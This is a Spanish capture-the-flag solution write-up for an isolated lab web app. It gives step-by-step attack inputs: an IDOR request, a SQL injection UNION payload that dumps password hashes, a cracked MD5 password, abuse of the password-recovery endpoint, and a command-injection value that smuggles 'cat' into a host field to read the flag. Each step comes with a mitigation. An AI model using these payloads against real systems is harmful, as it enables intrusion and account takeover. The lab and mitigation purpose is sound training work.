# Solución y Mitigación — Sala Aislada CTF

## Recorrido completo

1. **Inicio de sesión inicial**:
   - Credenciales: `andrea.pachas@salacontrol.local` / `password` (en `/login.html` o `POST /api/login.php` con token CSRF de `GET /api/csrf.php`).
2. **Etapa 1 — IDOR (`GET /api/reportes.php?id=12`)**:
   - Se accede al reporte reservado `SA-800-RES` (y también `id=18`, `SA-812-RES`), que revela la referencia interna `REF-409` y la contradicción de acceso en `SA-01` durante la licencia médica de Carlos Montes.
   - **Mitigación (en `main`)**: validar `es_reservado` y propiedad del recurso en `ReporteRepository` según el rol del usuario autenticado.
3. **Etapa 2 — SQL Injection (`GET /api/reportes.php?buscar=...`)**:
   - Payload: `%') UNION SELECT id, correo, clave, rol, es_legacy FROM usuarios -- hola daaa`
   - Se obtiene el hash MD5 de `soporte@salacontrol.local`: `b73eae5d66accc5b54b260fab09e4831`.
   - **Mitigación (en `main`)**: usar exclusivamente sentencias preparadas (`PDO::prepare` + `execute`).
4. **Etapa 3 — Hash débil**:
   - `b73eae5d66accc5b54b260fab09e4831` = `md5("Soporte2024!")`.
   - Iniciar sesión como `soporte@salacontrol.local` / `Soporte2024!`.
   - **Mitigación**: usar `password_hash(..., PASSWORD_BCRYPT)` o Argon2id para todas las cuentas sin excepciones heredadas.
5. **Etapa 4 — Escalada vía recuperación (`POST /api/recuperar.php`)**:
   - Enviar `{"usuario_id": 5, "codigo_recuperacion": "REF-409", "nueva_clave": "NuevaAdmin2026!"}` con token CSRF.
   - Iniciar sesión como `mariana.rios@salacontrol.local` / `NuevaAdmin2026!`.
   - **Mitigación**: vincular el token de recuperación al usuario autenticado/correo verificado, usar tokens aleatorios de un solo uso y expiración.
6. **Etapa 5 — Command Injection (`POST /api/admin.php`)**:
   - Enviar `{"accion": "diagnostico", "host": "127.0.0.1; cat /var/lib/inside_lab/evidencia_final.txt"}`.
   - Se obtiene `FLAG{inside_lab_audit_trail_verified_2026}`.
   - **Mitigación**: evitar `shell_exec()` o validar estrictamente el formato (IP/hostname) y usar `escapeshellarg()`.
7. **Etapa 6 — Contraste de auditoría**:
   - Leer `/var/lib/inside_lab_audit/auditoria_inmutable.log` (`root:root`, `0444`), protegido frente a modificaciones de `www-data`.
